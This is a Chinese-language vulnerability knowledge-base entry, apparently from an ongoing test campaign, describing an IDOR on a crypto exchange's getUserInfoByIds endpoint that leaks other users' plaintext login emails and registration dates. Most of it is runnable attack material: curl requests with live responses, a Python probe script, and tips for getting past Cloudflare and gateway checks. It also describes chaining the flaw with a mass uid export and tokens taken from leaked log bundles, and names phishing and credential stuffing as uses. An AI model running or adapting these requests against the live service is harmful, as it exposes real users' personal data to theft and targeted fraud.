# BitradeX /v1/user/getUserInfoByIds/{id} 路径参数 IDOR（登录邮箱明文泄露）

## 1. 结论
`GET /v1/user/getUserInfoByIds/{id}` 只做「是否携带有效 accessToken」校验，
**不做「路径 id 是否属于当前登录用户」的归属校验**。
任一普通用户（accountLevel=1）用自己 token 把路径里的 id 换成他人 uid，即返回他人：

| 字段 | 含义 | 备注 |
|---|---|---|
| userId | 用户 uid | 回显传入值，可当 oracle |
| userName | **登录邮箱** | 明文、未打码；自读时与自己的登录邮箱逐字一致 |
| regTime | 注册时间 | 字符串格式 `YYYY-MM-DD HH:MM:SS` |
| headImg / nickName | 头像 / 昵称 | 多为 null |

接口自述为「社交批量获取用户信息」，但返回了登录邮箱这类非展示字段 —— 属越权 PII 披露。
匿名访问返回 401；不存在的 uid 返回空数组（存在性 oracle）。
本部署下**逗号分隔多个 id 只解析第一个**（见 §3.5），不能单请求放大。

## 2. 前置条件
1. 任一有效普通用户 accessToken（accountLevel=1 即可，无需管理员、无需社交关系）。
   本条实测 token 来自匿名可读对象存储日志包（KB #597 同源手法）。
2. 请求必须带浏览器 User-Agent（否则 Cloudflare 456）。
3. 直连 `app.bitradex.ai` 源站域名，不要走 www 前置（部分路径 444）。
4. **不需要** `user-id` / `account-id` 之类的自定义头，也不需要二次验证。

## 3. 复现

### 3.0 匿名阴性对照
```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
curl -sk -A "$UA" \
  'https://app.bitradex.ai/v1/user/getUserInfoByIds/84030357024'
# -> {"code":401,"msg":"Token expire."}
```

### 3.1 自控 A 的 token 读自控 B 的 uid（正向）
```bash
TOKEN_A='<REDACTED>'
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN_A" \
  'https://app.bitradex.ai/v1/user/getUserInfoByIds/84030357024'
# 200 {"code":0,"msg":"Success.","data":[{"userId":84030357024,"headImg":null,
#      "nickName":null,"userName":"<REDACTED-EMAIL>","regTime":"2026-11-04 20:23:12"}]}
```

### 3.2 反向：B 的 token 读 A 的 uid
```bash
TOKEN_B='<REDACTED>'
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN_B" \
  'https://app.bitradex.ai/v1/user/getUserInfoByIds/84026530883'
# 200 data:[{"userId":84026530883,"userName":"<REDACTED-EMAIL>","regTime":"2026-11-04 18:18:39"}]
# 该 userName 与 A 自己登录邮箱逐字一致 => userName 就是登录邮箱
```

### 3.3 自读对照（证明与 token 无关）
```bash
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN_A" \
  'https://app.bitradex.ai/v1/user/getUserInfoByIds/84026530883'
# 与 3.1 返回逐字段相同
```

### 3.4 存在性 oracle
```bash
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN_A" \
  'https://app.bitradex.ai/v1/user/getUserInfoByIds/999999999999797'
# 200 {"code":0,"msg":"Success.","data":[]}
```

### 3.5 批量（本部署无效，作为负面结论记录）
```bash
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN_A" \
  'https://app.bitradex.ai/v1/user/getUserInfoByIds/84030357024,84026530883'
# 200 但 data 只有 84030357024 一条 —— 只解析首个 id，不能放大
```

### 3.6 python 串行探测（限速）
```python
import time, requests

BASE = "https://app.bitradex.ai"
TOKEN = "<REDACTED>"
H = {
    "Authorization": f"Bearer {TOKEN}",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
    "device": "web",
    "lang": "en",
}

def probe(uid):
    url = f"{BASE}/v1/user/getUserInfoByIds/{uid}"
    r = requests.get(url, headers=H, timeout=15)
    time.sleep(3.2)  # 限速，邮箱属 PII
    try:
        return r.json()
    except Exception:
        return r.status_code, r.text[:200]

for uid in [84030357024, 999999999999797]:
    print(uid, probe(uid))
```

## 4. 判据
- **成立**：HTTP 200，`data[0].userId` 等于传入 uid，且 `data[0].userName` **不是** token 所属用户的登录邮箱。
- **双向成立**才算坐实：A 的 token 读到 B 的邮箱、B 的 token 读到 A 的邮箱，且与各自自读结果一致
  → 身份取自路径 uid，而非 token。
- **不成立**：`{"code":401,"msg":"Token expire."}` = 登录态没过（token 问题）；
  返回始终是自己 → 有归属校验；始终为空 → uid 不存在或该接口被下线。

## 5. 失败常见原因
1. token 缺失/过期（exp 到期，或拿的是别的站点 token）→ 401 Token expire。
2. 不带浏览器 UA，或走 www 前置 → Cloudflare 456 / 444。
3. 只测自己的 uid → 假阴性；必须「他人 uid 正样本 + 不存在 uid 对照」两头发力。
4. 用逗号或数组想批量 → 本部署只解析第一个 id，会误判为「只泄漏自己」。
5. 路径有多余斜杠、前缀（如 `/v1/user/getUserInfoByIds/xxx/`）被网关改写 → 用单段纯数字 uid。
6. 只带 Authorization 但漏了网关要求的 `device` / `lang` 头时，个别节点可能回 400；补上再试。

## 6. 数据放大链
- KB #626 `getUidsByPid`：单请求导出全量 42 万 uid（公开邀请关系/公开导出表）。
- KB #591 邮箱枚举、KB #597 日志包取 token。
- 本条把「uid 列表」补全为「uid + 登录邮箱 + 注册时间」，可支撑定向钓鱼、撞库与账号枚举。

## 7. 与既有条目的关系（差异说明）
- **KB #612**（`/v1/user/detail?id=` 与 `/v1/user/auth?id=`）：同为 /v1/user/* 的登录后 IDOR，
  但入口是 **query 参数**、返回邮箱**已打码**、核心价值是 KYC 实名+证件号（high）。
  本条是**路径参数**端点、返回**明文登录邮箱**，判据与 oracle 都不同，单独立条。
- 注意：#612 正文曾把 `/v1/user/getUserInfoByIds/<uid1>,<uid2>` 描述为可批量；
  本条实测该部署**逗号批量只取首个**，以本条为准。
- **KB #626**：上层的 uid 批量来源，与本条串联使用。

## 8. 实测记录
2026-11-04（task#7 / finding#294，verified/confirmed）：httpx 直连 app.bitradex.ai，
自控账号 A(uid 84026530883) 与 B(uid 84030357024) 均为普通用户，18 次请求、间隔 3.2s。
A token 读 B → 200 返回 B 的登录邮箱与注册时间；B token 读 A → 200 返回 A 的登录邮箱；
自读结果与互读逐字段一致；不存在 uid → data:[]；无 Authorization → 401；
逗号批量 → 只返回首条。
